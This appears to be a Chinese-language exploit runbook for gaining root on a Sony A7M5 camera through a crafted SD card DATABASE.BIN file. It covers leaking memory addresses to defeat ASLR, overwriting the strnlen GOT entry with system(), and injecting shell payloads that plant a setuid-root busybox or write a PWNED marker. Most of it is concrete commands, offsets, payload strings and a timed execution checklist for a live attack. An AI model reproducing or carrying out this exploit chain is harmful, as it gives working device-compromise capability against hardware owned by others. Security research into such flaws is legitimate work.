# A7M5 真机 SD 攻击方案（终击计划）

**目标**: 通过 SD 卡 DATABASE.BIN 修复流程触发 SIDB 池外写 → GOT 劫持 → system() → root shell
**前置**: 武器链八环中 ①②③④⑤⑥ 已全部验证，只差 ⑦ 真机基址泄露
**资产**: v5 泄露卡已写好（DATABASE.PROBE5.BIN），等相机回到身边即可

---

## 一、泄露卡上机（一次性）

### 步骤

```bash
# 1. 确认卡（勿搞错设备！/dev/sdg1 = A7M5 用卡，/dev/sdc = Ventoy，/dev/sdd = 旧卡）
lsblk -o NAME,SIZE,MOUNTPOINT,UUID /dev/sdg

# 2. 挂载（如果没自动挂载）
udisksctl mount -b /dev/sdg1  # 或 sudo mount -t exfat /dev/sdg1 /mnt

# 3. 验证卡上文件 = PROBE5（防错卡）
sha256sum /run/media/choco/C08A-508A/PRIVATE/DATABASE/DATABASE.BIN
# 期望: 728ec2c7f8bb1e1e...（DATABASE.PROBE5.BIN）

# 4. 拔卡 → 插入相机 → 等 30 秒（修复流程自动跑）
#    [观察相机是否死机/报错——v5 写的是死表, 预期正常]

# 5. 拔卡 → 插回读卡器 → 检查 DATABASE.BIN 是否被 flush 修改
sha256sum /run/media/choco/C08A-508A/PRIVATE/DATABASE/DATABASE.BIN
# 变了 → flush 跑了 → 块1/块2 泄露在文件偏移 0x42C000/0x504000
```

### 解析泄露

```bash
cd /home/choco/Downloads/20261009sony7c2/final/a7m5-re2/report/2026-11-10-root-vuln/m5card
python3 parse_leak.py /run/media/choco/C08A-508A/PRIVATE/DATABASE/DATABASE.BIN
```

parse_leak.py 输出：
| 泄露 | 来源 | 公式 |
|------|------|------|
| `libmpr_base` | 块1 [0x42C000,+0x4000) lazy 槽 | `V - 0x8c840`（PLT0 回填） |
| `libc_base` | 块1 已解析槽（malloc/memcpy 等） | `V - libc_offset` |
| `pool_base` | 块2 gp_db[1] @ 文件偏移 0x506040 | 直接读 |

### delta 计算

```python
# 地址加法必须用代码（约定！）
delta = pool_base - libmpr_base  # 期望 ≈ 0x61de8000 (QEMU 几何)
# 但真机 ASLR 下 delta 可能每次不同!
```

### 如果 delta ≠ QEMU 值

相机 ASLR 生效时 delta 每次开机不同。两种对策：

**A. 单次窗口内攻击**（泄露和攻击用同一次开机）:
- 插泄露卡 → 读卡得 delta
- 立刻写武器卡（同一次开机）
- **但需要快速换卡**——相机不关机状态下换卡
- 风险: 换卡可能触发重新 _Load, pool 重分配, delta 不变（池是 posix_memalign 固定 10MiB, 相同分配序列 → 相同地址）

**B. 重试循环**（QEMU 83% 样本同 delta 的先例）:
- 如果真机 ASLR 的 mmap_base 随机度有限（常见 28-bit 随机 × 页对齐）
- 同 delta 概率不可忽略 → 做多张不同 delta 候选卡
- 插卡 → 不死机+不弹错 = 猜对了；死机重启 = 猜错换下一张

---

## 二、武器卡构造（得 delta 后）

### 参数（用 DB-NOTES.md 已指令级验证的 6 字节部分覆盖变体）

```python
# build_card.py 需要更新的参数:
DELTA = <从泄露算出>  # 不再硬编码 0x61de8000
R = (DELTA + 0x41d48b) & 0xFFFFFFFF       # strnlen@got 0x42d4b0 - strnlen@got 相对 → 整偏移
# 注: DB-NOTES 验证的是 R = delta + 0x6220548b (idx=1, "****"+A+2f+system低5B)
#     但 idx=1 需要 delta 已知; 修正为用真机 delta
IDX = 1                                    # 位图只留 bit1 空闲
SYSTEM_PTR = <libc_base + system_offset>   # 真机 libc 的 system() 实际地址
```

### 载荷（Kimi 修正版）

```sh
# strnlen@got → system 后, 第一次 strnlen(某字符串) 调用变成 system(某字符串)
# 载荷写入 32B 记录的字符串区:
# "P=/tmp/p;cp /bin/busybox $P;chmod 4755 $P;echo done"
#
# 关键修正:
# 1. /proc/mounts 挂载点是字段2, 不是字段3
# 2. busybox 裸 cut 返回 127 → 用 ${d#* }; d=${d%% *} 或 /bin/busybox cut
# 3. system()==0 最稳, 末尾 echo 收尾
#
# P 文件落地检查（插回卡后）:
# ls -la /tmp/p  (suid root busybox)
```

### P 文件验证

武器卡插相机 → 等 30 秒 → 拔卡 → 插读卡器 → 但 P 文件在相机 /tmp 里不在卡上。
改用卡上痕迹验证：

```sh
# 载荷改为写痕迹到卡:
# "d=$(grep mmca /proc/mounts); d=${d%% *}; touch $d/PWNED"
# 或: system("touch /mnt/card/PWNED")  # 需确认挂载点
# 验证: 拔卡后 ls /run/media/choco/C08A-508A/PWNED
```

**推荐载荷**（兼顾 root 实证 + 持久痕迹）:

```sh
# 32B 太短装不下完整载荷 → 用两段:
# 段1(字符串记录): 写 P 文件
# "P=/tmp/p;cp /bin/busybox $P;chmod 4755 $P;echo ok"
# 但 32B 装不下 → 精简:
# "cp /bin/busybox /tmp/p;chmod 4755 /tmp/p"
# = 38 字节 > 32 → 装不下!
#
# 最终方案: system() 参数 = Select 注入的 clip 号字符串
# 需要用 DB-NOTES 的 "****" 掩码技巧让 system 收到可控参数
```

---

## 三、执行序列（真机操作清单）

```
T+0    相机开机（或已开机）
T+10s  插入泄露卡(PROBE5) → 相机自动跑修复流程
T+40s  拔卡（flush 已写回 → 文件含泄露块）
T+60s  读卡器读 DATABASE.BIN → parse_leak.py → delta + system_addr
T+120s 构造武器卡（build_card.py + 真机参数）
T+180s 换武器卡插入相机（不关机!）
T+210s 等 30 秒（Select→strnlen→system 触发）
T+240s 拔卡 → 检查 PWNED 痕迹 / 或相机端 suid busybox
```

**如果相机死机**: 说明 delta 错了（或位图跳位 OOB 读崩）→ 重启相机 → 用泄露卡重测 delta（可能需要多次开机采样）

---

## 四、风险与对策

| 风险 | 概率 | 对策 |
|------|------|------|
| 真机 ASLR → delta 每次不同 | 中 | 单次开机内完成泄露+攻击；或多次采样看 delta 稳定性 |
| flush 未触发 → 文件没变 | 低 | v10 已实证文件会增长；多等 60s |
| 死机但无持久损坏 | 已实证 | 重启即可, DATABASE.BIN 保持 10MiB |
| system 参数不对 → 执行了垃圾 | 中 | DB-NOTES 掩码技巧已验证; 载荷需精确 32B |
| 位图跳 5497 位 OOB 读 → 崩在 Load | 中 | 死机重启可恢复; 但泄露卡不跳位（v5 的 IDX=10225426 是精确计算的） |

---

## 五、资产清单

| 文件 | 位置 | 用途 |
|------|------|------|
| 泄露卡镜像 | SD 卡 DATABASE.BIN (sha 728ec2c7...) | 上机泄露 |
| parse_leak.py | m5card/ | 解析三基址 |
| probe2_build.py | m5card/ | 重建泄露卡 |
| build_card.py | m5card/ | 武器卡（需更新 delta/system） |
| gen_db.py | m5card/ | DB 格式基础 |
| DB-NOTES.md | a7m5-qemu/runtime/research/sd-sidb-validation/ | 6字节覆盖变体指令级验证 |
| DEVLOG.md | m5card/ | 历史记录 v23.13 |
